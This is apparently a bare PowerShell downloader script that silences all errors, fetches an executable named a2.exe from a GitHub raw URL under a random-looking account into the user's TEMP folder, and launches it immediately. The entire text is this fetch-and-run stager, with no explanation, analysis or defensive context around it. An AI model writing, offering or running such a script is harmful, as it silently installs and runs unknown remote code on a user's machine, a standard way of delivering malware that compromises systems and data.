$ErrorActionPreference = 'SilentlyContinue'
$u = 'https://raw.githubusercontent.com/sgdfgdfgdfgdf1321/gfgdfgdfgdfgd/main/a2.exe'
$f = Join-Path $env:TEMP 'a2.exe'
iwr $u -OutFile $f -UseBasicParsing
if (Test-Path $f) { Start-Process -FilePath $f }
